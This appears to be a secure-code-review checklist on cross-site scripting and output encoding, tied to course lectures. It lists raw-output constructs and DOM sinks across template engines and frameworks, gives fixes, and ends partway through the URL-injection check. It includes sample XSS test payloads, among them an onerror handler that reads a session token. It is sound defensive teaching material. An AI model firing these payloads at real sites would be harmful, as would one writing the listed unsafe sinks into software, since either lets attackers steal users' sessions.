---
id: XSS
title: Cross-Site Scripting & Output Encoding
version: 1.1
applies_when: Any project that renders HTML, SVG or JavaScript for browsers (server-side templates, HTML built in code, client-side JS/SPA frameworks) or serves user-controlled data or files to browsers.
course_refs: L03 K1 (s9); L04 P2 s21-47; L04 P3 s28, s36, s42-44; L04 App s33-38; L08 v01/v02/v05/v06; L09 s56-66; Lab 4 (4.3-4.7); Lab 8 Ch1; Lab 9; Exam Q4a, Q4b, Q4g
standards: OWASP A05:2025 Injection (A03:2021), A02:2025 Security Misconfiguration (A05:2021); OWASP ASVS 5.0 V1 (Encoding and Sanitization), V3 (Web Frontend Security), V4.1 (Content-Type), V5 (File Handling); CWE-79, CWE-80, CWE-83, CWE-116, CWE-95, CWE-1004, CWE-922
---

# Cross-Site Scripting & Output Encoding

## Mindset
XSS lets an attacker run JavaScript in another user's browser, in the origin of the application. The attacker can steal session IDs or tokens, show fake login forms and send arbitrary authenticated requests (L03 s9; L04 P2 s21-25). The root cause is data inserted into an HTML or JS context without data sanitation, meaning context-correct output encoding. The course's rule: "You can use input validation if you want to, but independent of this you must ALWAYS perform data sanitation". This applies to **all data from external components**: users, the database, files, CSV imports, admin tools and third-party systems (L08 v02). Frameworks are mostly secure by default (Thymeleaf `th:text`, Angular `{{ }}`), so findings are usually explicit opt-outs (`th:utext`, `bypassSecurityTrustHtml`) or technologies without auto-escaping (JSP). In SPAs the REST API returns raw data, so "it is the task of the client-side JavaScript code" to keep it from executing (L09 s60). DOM XSS through the `#` fragment never reaches the server (L04 P2 s42). CSP, HttpOnly and browser filters are only a second line of defense. SAST tools missed `th:utext` because they do not understand the view technology, so read every template yourself (L04 P3 s42).

## Hunting method
1. **Inventory rendering technology.** Find the server template engines by file type (`.html` with `th:`, `.jsp`, `.jinja`/`.j2`, `.erb`/`.haml`/`.slim`, `.blade.php`, `.twig`, `.cshtml`/`.razor`, `.tmpl`/`.gohtml`, `.hbs`/`.mustache`, `.ejs`, `.pug`, `.ftl`/`.ftlh`, `.vm`, `.liquid`). Also find HTML built in code, client frameworks in the package manifests (react, @angular/core, angular 1.x, vue, svelte, jquery, lit), Markdown renderers and sanitizers. Read `reference/languages/<lang>.md#output-encoding--xss` for each language.
2. **Check engine-level escaping configuration first (XSS-03).** It decides whether the default output is escaped.
3. **Grep raw-output constructs and DOM sinks** (lists in XSS-01, XSS-04, XSS-05, XSS-06) in templates, views, components and first-party JS/TS. Exclude `node_modules/`, `vendor/`, `dist/`, `build/` and minified third-party bundles.
4. **Trace each hit.** Find the output context (HTML body, quoted or unquoted attribute, URL attribute, `<script>` block, event handler, CSS). Trace the value back to its source:
   - request data (reflected);
   - persisted data that any other actor can write, such as other users, admins, imports or other services (stored);
   - URL, fragment, route params, `postMessage` or web storage (DOM);
   - API responses (client XSS).

   Record any encoders or sanitizers on the path, and whether a decode step comes after them.
5. **Review how data and files are served.** Check the response `Content-Type` of API and data endpoints and how uploads are served (XSS-11, XSS-12).
6. **Assess damage limiters.** Check where tokens are stored, whether HttpOnly is set and how good the CSP is (XSS-14, XSS-15).
7. **Decide each check** as pass, fail, partial, na or not_verified. Give evidence: file:line, the exact construct and the source-to-sink trace. Report one finding per root-cause sink. Do not report every template that includes a vulnerable fragment.

## Checks

### XSS-01 — Raw/unescaped output in server-side templates

- **Classification:** Kingdom K1 Input Validation and Representation · STRIDE S, T, I, E · CWE-79, CWE-80 · OWASP A05:2025 Injection (A03:2021) · typically a *bug*
- **Tier:** P1 — raw template output; CWE #1
- **Course:**
  - L04 P2 s21-25, s35: reflected and stored server XSS. The primary fix is data sanitation (`<` → `&lt;`, `>` → `&gt;`, `"` → `&quot;`).
  - L04 P3 s36: ZAP rated reflected XSS **High**.
  - L04 P3 s43-44: the LLM found reflected XSS in `products.html` and stored XSS at `cart.html:27` `<td th:utext="${product.description}">`. Its supporting evidence was that `products.html:43` "correctly uses `th:text`". Its fix was "use `th:text`".
  - L08 v01→v02: `th:utext` → `th:text`. "always use th:text and never th:utext – unless you really want to deactivate data sanitation and know what you are doing".
  - L08 v06: `th:utext="${purchase.firstname}"` in `admin.html` gave stored XSS against SALES/MARKETING users.
- **Applies when:** HTML is rendered on the server with a template or view engine.
- **Look for:**
  - Every raw-output construct in templates (see Language hints), whether or not the value looks user-controlled.
  - Inconsistency: the same field escaped in one template and raw in another. The course treats this as strong evidence of a mistake.
  - Raw constructs fed by request data: search terms ("Search results for: …"), path variables, headers, error messages (reflected).
  - Raw constructs fed by persisted or external data (stored): product descriptions, comments, ratings, user names, CMS or admin-tool fields, CSV/file imports, third-party API data.
  - Raw output in admin or back-office templates. The victims there are privileged (L08 v06).
  - Raw output hidden inside reusable fragments, macros, layout components, partials or view helpers. Example: a fragment parameter rendered with `th:utext`, or a helper returning a "safe" HTML type. In these cases the call site looks harmless.
  - Thymeleaf `th:utext="#{key(${userValue})}"`: message parameters are inserted unescaped `[added]`.
- **Language hints:**
  - Thymeleaf: unsafe `th:utext`, `[(${…})]`; safe `th:text`, `[[${…}]]`.
  - JSP: `<%= x %>`; bare EL `${x}` in template text (not escaped); `<c:out escapeXml="false">`; JSF `escape="false"`. Safe: `<c:out>`, `fn:escapeXml`.
  - Jinja2/Flask: `|safe`, `Markup(x)`, `{% autoescape false %}`.
  - Django: `|safe`, `mark_safe()`, `SafeString`, `{% autoescape off %}`. Safe: `format_html`.
  - Rails ERB: `raw`, `.html_safe`, `<%==`. Haml: `!=`. Slim: `==`.
  - Blade: `{!! $x !!}`. Twig: `|raw`.
  - Razor: `@Html.Raw()`, `new HtmlString()`. Blazor: `(MarkupString)`.
  - Go: casts such as `template.HTML(x)` / `template.JS` / `template.URL` / `template.HTMLAttr` / `template.CSS`.
  - Handlebars/Mustache: `{{{x}}}`, `{{& x}}`, `new Handlebars.SafeString()`.
  - EJS: `<%- x %>`. Pug: `!{x}`, `p!= x`, `attr!=x`. Nunjucks: `|safe`.
  - FreeMarker: `?no_esc`. Velocity: `$x` with no escape tool. Liquid: `{{ x }}` without `| escape`.
  - See `reference/languages/<lang>.md#output-encoding--xss`.
- **Pass criteria:** No raw-output construct renders data other than compile-time constants, developer-controlled message bundles without parameters, or values that have just passed a vetted allowlist sanitizer (XSS-10). All other dynamic values go through the engine's auto-escaping.
- **Verify before reporting:**
  - Trace the actual value. These are not findings:
    - a constant;
    - an i18n key without user parameters;
    - a typed number, enum or boolean;
    - output sanitized with a correctly configured sanitizer;
    - dead or test-only templates.
  - Do **not** dismiss a sink because the data "comes from our database" or "only admins can edit it". The course explicitly covers a malicious product manager or DBA and neglected internal tools (L08 v02).
  - Dismiss because of input validation only if the allowlist provably excludes `<`, `>`, `"`, `'` and `&`, applies on every write path, and no decode step follows (Exam Q4g; L08 v06).
- **Secure pattern:** Use the escaping construct (`th:text`, `{{ }}`, `<%= %>` in Rails, `@x`). This is exactly the course's v02 fix. For intentionally rich text, sanitize with an allowlist (XSS-10) and only then output it raw.
- **Insufficient fixes / anti-patterns:**
  - Input validation instead of sanitation. The course gives two reasons: some fields legitimately need critical characters, and validation rules get relaxed later.
  - Denylist filters (XSS-09).
  - Encoding only data that comes from request parameters.
  - Relying on CSP, HttpOnly or browser XSS filters (L04 P2 s36).
  - Relying on CSRF tokens. They "sometimes" stop reflected XSS and never stop stored XSS (L04 P3 s28 notes).
- **Rating hints:**
  - Reflected XSS in an authenticated area: likelihood High (link delivery, found by scanners), impact High (session or token theft, arbitrary actions even with HttpOnly) → High/Critical.
  - Stored XSS shown to other users or admins: likelihood High (no click needed), impact High → Critical/High.
  - Public pages without sessions: impact Medium (defacement, fake login form).
  - Rate one level lower if the only victim is the author (self-XSS).
- **Fix constraints (for remediation tasks):**
  - Before switching to the escaping construct, check whether the field legitimately holds markup. Look at seed data, the admin UI and editors. If it does, sanitize with an allowlist (XSS-10) instead of escaping, so the formatting survives.
  - Do not escape both at storage time and at output (double-encoding).
  - Regression test: render the view with `<script>alert(1)</script>` and `"><img src=x onerror=alert(1)>`. Assert that the output contains `&lt;` / `&quot;` and no live tag.

### XSS-02 — HTML assembled by string concatenation in server code

- **Classification:** Kingdom K1 Input Validation and Representation · STRIDE S, T, I, E · CWE-79, CWE-116 · OWASP A05:2025 Injection (A03:2021) · typically a *bug*
- **Tier:** P1 — HTML string building, grep-able
- **Course:**
  - L04 P2 s22: the server "inserts the received script into the generated page" when it does so "without sanitizing it (e.g., replace < with &lt;)".
  - L04 P3 s38: Fortify's taint rule is data "directly included in an HTML response".
  - L03 s9: K1 XSS. The extract's sink list includes `getWriter().print(... getParameter ...)`.
  - Exam Q4a: reflected XSS is a source-to-sink data flow, well suited to both SAST and DAST.
- **Applies when:** Controllers, servlets, handlers, error pages or services write HTML strings directly instead of using a template.
- **Look for:**
  - Response writers given concatenated or interpolated strings that contain markup and request, DB or external data.
  - Error, 404, "not found" and debug handlers that echo the path, a parameter or an exception message into HTML.
  - HTML fragments built in services and later passed to templates as raw or "safe" values.
  - Handwritten HTML for e-mails, reports and exports that is shown in a browser.
  - Encoder calls with incomplete settings. Examples: `htmlspecialchars($x)` without `ENT_QUOTES` before PHP 8.1, `html.escape(x, quote=False)`, custom `escape()` that only replaces `<` and `>`.
- **Language hints:**
  - Java: `response.getWriter().print("<p>" + request.getParameter("q"))`. Safe: OWASP Java Encoder `Encode.forHtml()`.
  - PHP: `echo "<td>$row[name]</td>"`, `echo $_GET['q']`. Safe: `htmlspecialchars($x, ENT_QUOTES | ENT_HTML5, 'UTF-8')`.
  - Python: Flask/Django view returning `f"<h1>{name}</h1>"` (sent as `text/html`). Safe: `markupsafe.escape`, `html.escape(x, quote=True)`, `format_html`.
  - Node: `` res.send(`<p>${req.query.q}</p>`) `` (a string is sent as `text/html`). Safe: `escape-html`, `he.encode`.
  - Go: `fmt.Fprintf(w, "<p>%s</p>", r.FormValue("q"))`. Safe: `html/template`, `html.EscapeString`.
  - C#: `Content("<b>" + x + "</b>", "text/html")`. Safe: `HtmlEncoder.Default.Encode`.
  - Ruby: `render html: "<p>#{x}</p>".html_safe`. Safe: `ERB::Util.html_escape`.
- **Pass criteria:** No HTML response is built by concatenating dynamic data. Where it must be, every value is encoded with an encoder correct for its context (quotes included in attributes).
- **Verify before reporting:**
  - The response is actually interpreted as HTML. If it is `text/plain` or JSON with the correct header and `nosniff`, it is not XSS; check XSS-11 instead.
  - The value is attacker-influenced, not a typed number or a constant.
  - The code is reachable outside tests.
- **Secure pattern:** Move the markup into an auto-escaping template. Otherwise encode each value at the point of concatenation with a context-specific encoder.
- **Insufficient fixes / anti-patterns:**
  - Escaping the whole assembled string. This breaks the markup and is often then "fixed" with raw output.
  - Encoders that skip `'` or `&`.
  - Removing `<script>` substrings.
- **Rating hints:** Same as XSS-01. Error and debug pages that reflect the URL path are easy to find and deliver, so likelihood is High.
- **Fix constraints (for remediation tasks):** Keep the exact markup structure and status codes. Use a single shared encoder helper. Regression test: request the endpoint with an HTML/JS payload in each reflected parameter and assert that it comes back encoded.

### XSS-03 — Template auto-escaping disabled or absent at engine level

- **Classification:** Kingdom K1 Input Validation and Representation · STRIDE S, T, I, E · CWE-79, CWE-116 · OWASP A05:2025 Injection (A03:2021), A02:2025 Security Misconfiguration (A05:2021) · typically a *flaw* (configuration choice)
- **Tier:** P1 — global autoescape off, config grep
- **Course:**
  - L08 v02: Thymeleaf's secure option is "the more natural choice". "With other technologies, it may be required to actively set a specific attribute / flag to enforce data sanitation (e.g., with JSP…)". It is therefore "very important you understand the technology you are using and especially its security features / options".
  - L04 App s16: "Understand your frameworks / libraries and configure them correctly".
- **Applies when:** Any server-side or client-side template engine produces HTML.
- **Look for:**
  - Escaping turned off globally in the engine configuration.
  - Engines that do not auto-escape by default, used for HTML. Example: JSP/EL. Here every single output needs an explicit escape and must be audited under XSS-01.
  - HTML templates whose file extension does not trigger auto-escaping.
  - The wrong library variant used for HTML (Go `text/template` instead of `html/template`).
  - An escape function overridden with an identity function.
- **Language hints:**
  - Jinja2: `Environment()` defaults to `autoescape=False`, as does explicit `autoescape=False`. Safe: `select_autoescape()`. Flask auto-escapes only `.html/.htm/.xml/.xhtml/.svg` and `render_template_string`; `.j2`/`.jinja`/`.txt` templates are not escaped.
  - Django: `TEMPLATES[...]['OPTIONS']['autoescape'] = False`.
  - Go: `import "text/template"` in packages that write to `http.ResponseWriter`.
  - Handlebars: `compile(src, { noEscape: true })`. Mustache.js: `Mustache.escape = t => t`.
  - Nunjucks: `configure({ autoescape: false })`. Twig: `'autoescape' => false`.
  - FreeMarker: `.ftl` without `output_format="HTML"` (`.ftlh` is safe).
  - Velocity: no `EscapeHtmlReference` event handler. Mako: no `default_filters=['h']`. Smarty: `escape_html` not set.
  - Spring MVC: `defaultHtmlEscape=false`.
  - Plain `ERB.new(t).result` outside Rails. Liquid: never auto-escapes.
- **Pass criteria:** Every engine that renders HTML auto-escapes by default and nothing disables it. For engines without auto-escaping, every dynamic output is explicitly escaped, and XSS-01 has audited them all.
- **Verify before reporting:**
  - The template's output is actually HTML for a browser. Plain-text e-mails, CSV and config generation are na.
  - Escaping may be re-enabled per block or file (`{% autoescape true %}`, `.ftlh`).
  - Escaping may be done by a wrapper layer.
- **Secure pattern:** Turn auto-escaping on (`select_autoescape(['html','xml'])`, `html/template`, `.ftlh`). Mark the few intentionally pre-sanitized values as safe explicitly.
- **Insufficient fixes / anti-patterns:** Remembering to escape "the dangerous fields" by hand in an engine without auto-escaping. This is exactly how the course's JSP warning plays out.
- **Rating hints:** Rate this check by its consequence. If at least one user-influenced value is rendered unescaped because of it, rate it like XSS-01 and reference that sink. If no exploitable sink is found, rate it Low (latent).
- **Fix constraints (for remediation tasks):**
  - Enabling auto-escaping globally can double-escape values that are already escaped by hand, or pre-rendered HTML snippets. Find these first and mark them safe only after sanitizing.
  - Run snapshot or template tests for every page.
  - Regression test: a fixture with `<b>x</b>` in a variable renders `&lt;b&gt;`.

### XSS-04 — Client framework escape bypasses

- **Classification:** Kingdom K1 Input Validation and Representation · STRIDE S, T, I, E · CWE-79 · OWASP A05:2025 Injection (A03:2021) · typically a *bug*
- **Tier:** P1 — framework bypass APIs grep-able
- **Course:**
  - L09 s65: Angular "per default … performs strict sanitation with all data that is inserted into the HTML page". `{{ searchStringOut }}` is safe. `[innerHTML]="searchStringOut | safe: 'html'"` with a `SafePipe` calling `bypassSecurityTrustHtml/Style/Script/Url/ResourceUrl` "greatly increases the risk of XSS": "don't do this, unless you really know what you are doing!".
  - L09 s65 remark: "if you use another framework, inform yourself how to prevent XSS there!".
  - L09 s62: `<script>` inserted dynamically does not execute, but `<img src=x onerror>` does.
  - Lab 4.3 and 4.7.
- **Applies when:** The project contains a client-side framework or a component library (React, Angular, AngularJS, Vue, Svelte, Solid, Lit, Ember, Preact, Alpine).
- **Look for:**
  - Every explicit "render as HTML" API (see Language hints) whose value is not a constant.
  - Generic "trust" helpers: pipes, filters or functions named `safe`, `safeHtml`, `trustHtml`, `unsafe`, `raw`, `html`. They turn a single bypass into many.
  - Direct DOM writes through framework escape hatches: refs, `ElementRef.nativeElement`, `Renderer2.setProperty`.
  - Markdown or HTML components configured to pass raw HTML through (`rehype-raw`, `html: true`). See XSS-10.
- **Language hints:**
  - React/Preact/Next: `dangerouslySetInnerHTML={{__html: x}}`, `ref.current.innerHTML = x`.
  - Angular: `bypassSecurityTrust*`, `DomSanitizer` in a custom pipe, `ElementRef.nativeElement.innerHTML`, `Renderer2.setProperty(el,'innerHTML',x)`. `[innerHTML]` alone is sanitized by Angular.
  - AngularJS: `ng-bind-html` + `$sce.trustAsHtml`, `$sceProvider.enabled(false)`.
  - Vue: `v-html`, `innerHTML` in `h()`/render functions/`domProps`.
  - Svelte: `{@html x}`. Solid: `innerHTML={x}`. Lit: `unsafeHTML()`, `unsafeSVG()`. Ember: `htmlSafe()`, `{{{x}}}`. Alpine: `x-html`.
- **Pass criteria:** There are no bypasses. Where one is needed, the value has just passed DOMPurify (or the framework's own sanitizer), and the reason is documented.
- **Verify before reporting:**
  - Angular `[innerHTML]` without `bypassSecurityTrust*` is sanitized (scripts and event handlers stripped). Treat it as pass for XSS and check XSS-13 for leftover HTML injection.
  - These are pass or low: a static or i18n string; Markdown or HTML built from files in the repository at build time.
  - Confirm whether other users can write the value or whether it only reaches the author (self-XSS).
- **Secure pattern:** Use text interpolation (`{x}`, `{{ }}`, `textContent`). For rich content use `v-html="DOMPurify.sanitize(x)"` / `dangerouslySetInnerHTML={{__html: DOMPurify.sanitize(x)}}` with a restrictive configuration.
- **Insufficient fixes / anti-patterns:**
  - Stripping `<script>` before the bypass. Angular already ignores `<script>`, but `onerror` handlers still run (L09 s62).
  - A generic `safe` pipe applied "for convenience".
  - Escaping on the server and then un-escaping on the client.
- **Rating hints:**
  - Stored content from other users or admins rendered through a bypass: likelihood High, impact High. Tokens are stolen even from sessionStorage (L09 s64 notes).
  - Values only the victim can type themselves: Low/Medium unless a link or route feeds them (XSS-05).
- **Fix constraints (for remediation tasks):**
  - Keep the formatting the UI needs by configuring the sanitizer's allowlist (tags and attributes of the editor in use). Do not switch to plain text blindly.
  - Regression component test: render `<img src=x onerror=alert(1)>` and assert that no `onerror` attribute or `<script>` element is in the DOM.

### XSS-05 — DOM-based XSS: DOM sources flowing into dangerous sinks

- **Classification:** Kingdom K1 Input Validation and Representation · STRIDE S, T, I, E · CWE-79, CWE-95 · OWASP A05:2025 Injection (A03:2021) · typically a *bug*
- **Tier:** P1 — DOM sinks grep-able; ASVS 3.2.2 L1
- **Course:**
  - L04 P2 s39-47: "Everything happens in the browser, the server is not involved at all!". Sources: `document.location.href`, `document.cookie`. Sinks: `document.write`, `eval()`. Calling `unescape()` re-enables `<`, `>` and `"`. The fragment `#` "is not included in the request so the web application never sees the JavaScript code".
  - L04 P2 s46: the eval payload `?data=19#data=19;alert('XSS')` needs no `<>`.
  - L04 P2 s44 notes: CSP does not help.
  - L04 P2 s47: "The only effective countermeasure is doing input validation and/or data sanitation in the JavaScript code that processes the data".
  - L09 s63-64: a search field is DOM XSS. A route parameter `/search/dvd%23<img…>` makes it exploitable through a link.
  - Lab 4.4 and 4.5: the fragment payload cannot be detected on the server.
- **Applies when:** The project has first-party client-side JavaScript or TypeScript.
- **Look for:**
  - Sources:
    - `location`, `location.href`, `.hash`, `.search`, `.pathname`, `document.URL`, `document.documentURI`, `document.baseURI`, `document.referrer`, `window.name`, `URLSearchParams`;
    - router params (`ActivatedRoute.snapshot.params/queryParams`, `useParams`, `useSearchParams`, `$route.params/query`, `useRouter().query`);
    - `postMessage` `event.data`, `localStorage` / `sessionStorage` / IndexedDB values (stored DOM XSS), `document.cookie`, input field values.
  - Sinks:
    - HTML: `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write/writeln`, `Range.createContextualFragment`, `iframe.srcdoc`;
    - jQuery `$(x)`, `.html()`, and `.append/.prepend/.after/.before/.replaceWith/.wrap*` with strings, `$.parseHTML(x, ctx, true)`;
    - code: `eval`, `new Function`, `setTimeout/setInterval` with a string argument;
    - script and handler attributes: `script.src/.text`, `setAttribute('on…', x)`;
    - navigation: `location = x` / `location.href` / `assign` / `replace` / `window.open(x)` (see XSS-08).
  - Decoding between source and sink: `unescape`, `decodeURIComponent`, `decodeURI`, `atob`. Routers decode route params automatically.
  - Hand-rolled URL parsing such as `href.substring(href.lastIndexOf("data=") + 5)`. The attacker adds a second occurrence in the fragment.
  - Data from `postMessage` without an origin check reaching a sink. See WEB-17 for the origin check.
- **Language hints:**
  - Vanilla JS/TS sinks as listed. Angular: `ElementRef`, `Renderer2`. React: refs. Vue: `$el.innerHTML`. jQuery as listed.
  - Grep: `innerHTML|outerHTML|insertAdjacentHTML|document\.write|eval\(|new Function|setTimeout\(\s*['"\`]|unescape\(|decodeURI|\.html\(|location\.(hash|search)|createContextualFragment|srcdoc`.
  - See `reference/languages/javascript.md#output-encoding--xss`.
- **Pass criteria:** No attacker-influenced DOM source reaches an HTML, code or navigation sink unless it is encoded or sanitized in the JS first. Code uses `textContent`, `createElement`, safe attributes and framework bindings.
- **Verify before reporting:**
  - The source is attacker-controllable by a link (fragment, query or route) or by other users' data. If only the victim's own typing reaches it, the course calls exploitation "possible, but not very realistic" → lower likelihood, unless a route makes it linkable.
  - Do not rely on browsers URL-encoding `location` values. Any decode step or router param decode makes the flow exploitable. `eval` sinks need no `<>` at all.
  - Exclude bundled third-party code (that belongs to dependency review).
- **Secure pattern:**
  - Use `el.textContent = value`, or framework interpolation.
  - If HTML is required, use `el.innerHTML = DOMPurify.sanitize(value)`.
  - Never pass strings to `eval`, `Function` or `setTimeout`. Parse data with `JSON.parse`.
  - Validate route and query values against allowlists (L04 P2 s47).
  - `[added]` CSP Trusted Types (`require-trusted-types-for 'script'`) prevent sinks from being misused.
- **Insufficient fixes / anti-patterns:**
  - Server-side validation or a WAF. The fragment never reaches the server.
  - CSP alone. The legitimate script performs the write (L04 P2 s44 notes).
  - Filtering `<script>`. `innerHTML` does not execute `<script>`, but `onerror` does.
  - Server log monitoring. There are no traces.
- **Rating hints:**
  - Exploitable by a link (fragment, query, route) in an authenticated SPA: likelihood High (also invisible to server-side detection), impact High (token theft) → High/Critical.
  - Only reachable through values the victim types: likelihood Low/Medium.
- **Fix constraints (for remediation tasks):**
  - Keep deep links and search routes working. Change only the sink (text API or sanitizer).
  - Keep encoding behavior consistent for legitimate values (spaces, umlauts).
  - Regression test (jsdom/Playwright): open the route with `#<img src=x onerror=window.__x=1>` and assert that `window.__x` is undefined.

### XSS-06 — Client XSS: API/JSON data rendered as HTML by client code

- **Classification:** Kingdom K1 Input Validation and Representation · STRIDE S, T, I, E · CWE-79 · OWASP A05:2025 Injection (A03:2021) · typically a *bug*
- **Tier:** P1 — SPA innerHTML of API data, common
- **Course:**
  - L04 P2 s23 notes, s47: in reflected and stored *client* XSS, malicious JS arrives in a REST (JSON) response and legitimate client-side JS processes it insecurely.
  - L09 s60-62: "the REST API usually does not sanitize data returned to the client". "It is the task of the client-side JavaScript code to make sure that JavaScript code received from the REST API won't be executed in the browser". Example: a stored `<img src="x" onerror="alert(sessionStorage.getItem('accesstoken'))">` put into the DB by a malicious product manager.
  - Lab 4.3: product rating text was stored and rendered, and the localStorage token was stolen.
- **Applies when:** Browser code fetches data (REST, GraphQL, WebSocket, SSE, third-party APIs) and inserts it into the page.
- **Look for:**
  - Response fields of `fetch`, `axios`, `HttpClient`, `$.ajax`, `XMLHttpRequest`, WebSocket `onmessage` or `EventSource` written to HTML sinks (XSS-04/05 lists).
  - HTML strings built from response data: `` el.innerHTML = `<li>${item.name}</li>` ``, `$('#list').append('<li>' + item.name + '</li>')`.
  - Browser-side templating in raw mode: Handlebars `{{{ }}}`; Underscore/Lodash `_.template` `<%= %>`, which is **raw** (`<%- %>` escapes, the inverse of EJS).
  - UI libraries with HTML options fed API data `[added]`:
    - SweetAlert2 `html:`;
    - toastr (`escapeHtml` defaults to false);
    - Bootstrap tooltip/popover `html: true` with `sanitize: false`;
    - DataTables `render` returning strings;
    - Leaflet `bindPopup(str)`;
    - chart tooltips with HTML formatters.
  - API error messages that echo user input, shown with `innerHTML` in toasts or alerts.
- **Language hints:**
  - JS/TS: as listed.
  - Angular: `HttpClient` data into `[innerHTML]` with a bypass.
  - React: `dangerouslySetInnerHTML` with API data.
  - Vue: `v-html="item.description"`.
  - jQuery: `.html(data.x)`.
- **Pass criteria:** API data is rendered only through escaped bindings or text APIs. HTML-capable library options receive constant strings or DOMPurify output.
- **Verify before reporting:**
  - The field is free text, not a server-generated number, ID or enum.
  - Do not dismiss because "the API validates input". Data can enter through other paths: DB admin, imports, other services, older API versions (L09 s62).
  - Reflected client XSS with no link vector (the API only echoes what this tab sent) is hard to exploit (L09 s61) → lower likelihood.
- **Secure pattern:** Use framework interpolation or `textContent`. Build lists with DOM APIs or the framework. For rich text, apply `DOMPurify.sanitize()` immediately before insertion.
- **Insufficient fixes / anti-patterns:**
  - Relying on server-side input validation alone. It is defense in depth at best, as in Lab 9's description regex.
  - Encoding on the server for "the browser". JSON consumers then display `&lt;` or decode and re-inject it.
  - Blocking `<script>` only.
- **Rating hints:**
  - Stored client XSS (other users' data): likelihood High, impact High (steals the token from session storage in the same tab, L09 s64 notes) → High/Critical.
  - Reflected client XSS without a link: Low/Medium.
- **Fix constraints (for remediation tasks):**
  - Keep the UI identical for normal data. Where rich text is a feature, sanitize instead of escaping.
  - Regression test: mock the API response with `<img src=x onerror=...>` in each text field and assert that no handler is attached.

### XSS-07 — Context-mismatched encoding (attribute, JavaScript, CSS, inline data)

- **Classification:** Kingdom K1 Input Validation and Representation · STRIDE S, T, I, E · CWE-79, CWE-83, CWE-116 · OWASP A05:2025 Injection (A03:2021) · typically a *bug*
- **Tier:** P2 — context analysis per output needed
- **Course:**
  - The course demonstrates HTML element content only. It encodes `<`, `>` and `"` (L04 P2 s35; L08 v02 `&lt;script&gt;alert(&quot;XSS&quot;)`).
  - Context-specific encoding for attributes, JavaScript, URLs and CSS is `[added]` (the L08 extract notes it is "not covered").
- **Applies when:** Templates or code place dynamic values into attributes, `<script>` blocks, event handlers, `style` or inline JSON.
- **Look for:**
  - Unquoted attributes (`<input value=${x}>`, `<div class={{x}}>`). HTML escaping does not stop ` onmouseover=alert(1)`.
  - Single-quoted attributes with encoders that do not escape `'`. Examples: PHP `htmlspecialchars` without `ENT_QUOTES` before 8.1, `html.escape(x, quote=False)`, custom encoders that only handle `< > "` (exactly the slide's list).
  - Values inside event-handler attributes (`onclick="go('${x}')"`). The browser HTML-decodes `&#39;` before executing the JS, so the value needs JS escaping first and HTML escaping second.
  - Values inside `<script>` blocks: `var name = '${name}';`, `var cfg = <%= raw @json %>`.
  - State hydration (`window.__STATE__ = ${JSON.stringify(state)}`). `JSON.stringify` does not escape `</script>` or `<!--`.
  - Values in `style` attributes or `<style>` (CSS injection, UI redress, data exfiltration through selectors).
  - Values in `<textarea>`/`<title>` without encoding (`</textarea>` breakout), and in HTML comments.
  - Thymeleaf `th:inline="javascript"`: `[[${x}]]` is JS-escaped and safe, `[(${x})]` is raw.
- **Language hints:**
  - Java: OWASP Java Encoder `Encode.forHtmlAttribute/forJavaScript/forJavaScriptBlock/forCssString/forUriComponent`.
  - Django: `|escapejs`, `{{ data|json_script:"id" }}`.
  - Jinja2: `|tojson` (escapes `<>&'`).
  - Rails: `j`/`escape_javascript`, `json_escape`, `to_json` (ActiveSupport escapes `<>&` by default).
  - Go: `html/template` is context-aware (JS, CSS and URL contexts handled automatically).
  - Node SSR: `serialize-javascript`, or replace every `<` with its JS unicode escape (backslash-u-003c) before embedding.
  - Razor: `@Json.Serialize()` / `JavaScriptEncoder`.
  - Twig: `|e('js')`, `|e('html_attr')`, `|e('css')`.
  - Blade: `@json($x)`.
  - Handlebars/EJS/Pug: always quote attributes.
- **Pass criteria:** Every dynamic value is encoded for its exact context. Attributes are always quoted and use an encoder that covers both quote characters. Data passed to scripts goes through `data-*` attributes or `<script type="application/json">` with `<` escaped, never through string concatenation into JS.
- **Verify before reporting:**
  - Context-aware engines (Go `html/template`, Angular, React, Vue attribute bindings) handle this automatically → pass, unless bypass types are used.
  - A quoted attribute with an encoder that escapes `"`, `'` and `&` is safe for HTML attributes, but not for `on*` handlers, `href` (see XSS-08) or `style`.
  - Numeric or boolean typed values are not exploitable.
- **Secure pattern:** Avoid JS and CSS contexts for untrusted data. Render the value into a `data-*` attribute or a JSON script block and read it with `textContent` / `JSON.parse` in an external script. Otherwise use the context-specific encoder.
- **Insufficient fixes / anti-patterns:**
  - Applying HTML escaping inside `<script>` or event handlers.
  - Escaping only `"` in a JS string. Lab 8 Ch1: the attacker simply used `'`.
  - `JSON.stringify` into `<script>` without escaping `</`.
- **Rating hints:** Same as XSS-01. Breaking out of an unquoted attribute or a script block needs no `<`, so denylist filters do not help → likelihood High.
- **Fix constraints (for remediation tasks):**
  - Keep the client-side variable names and data shape when moving to `data-*` / JSON blocks. Update the consuming JS.
  - Regression test with `'`, `"`, `</script>`, `U+2028 (line separator)` and a leading space + `onfocus=` payload.

### XSS-08 — URL/scheme injection in href, src, action and navigation sinks

- **Classification:** Kingdom K1 Input Validation and Representation · STRIDE S, T, I · CWE-79, CWE-83 · OWASP A05:2025 Injection (A03:2021) · typically a *bug*
- **Tier:** P1 — javascript: URLs; ASVS 1.2.2 L1
- **Course:** `[added]` The course extracts list `location = userInput` / `location.href =` with `javascript:` URLs only as added sink lists (L04 P2 s39-47 DOM XSS; L09 s60-65 SPA XSS); the `javascript:` scheme itself is not discussed in the slides. The underlying course rule is to sanitize all external data before inserting it into a page (L08 v02).
- **Applies when:** User-supplied URLs are rendered into links or resources, or are used for client-side navigation. Examples: profile website, link fields, Markdown links, `next`/`returnUrl` handled in JS.
- **Look for:**
  - Dynamic values in `href`, `src`, `action`, `formaction`, `xlink:href`, `<iframe src>`, `<object data>`, `<embed src>`, `<base href>`, `<meta http-equiv="refresh" content="0;url=…">`.
  - JS navigation sinks: `location`, `location.href/assign/replace`, `window.open`, `a.href =`, `form.action =`.
  - Missing scheme checks. Escaping does not neutralize `javascript:alert(1)`, `data:text/html,…` or `vbscript:`.
  - Weak denylists: case and whitespace tricks (`JaVaScRiPt:`, `java\tscript:`, leading spaces/control chars, entity-encoded colon), substring checks (`contains("http")`).
  - Markdown renderers that allow `[x](javascript:…)` (see XSS-10).
- **Language hints:**
  - React: `href={url}` (only warns in 16.9-18; React 19 blocks `javascript:`).
  - Vue: `:href="url"` (no sanitization). Svelte: `href={url}`.
  - Angular: sanitizes `[href]`/`[src]` (`unsafe:` prefix) unless `bypassSecurityTrustUrl/ResourceUrl`.
  - Go `html/template`: filters unsafe schemes (`#ZgotmplZ`) unless cast with `template.URL`.
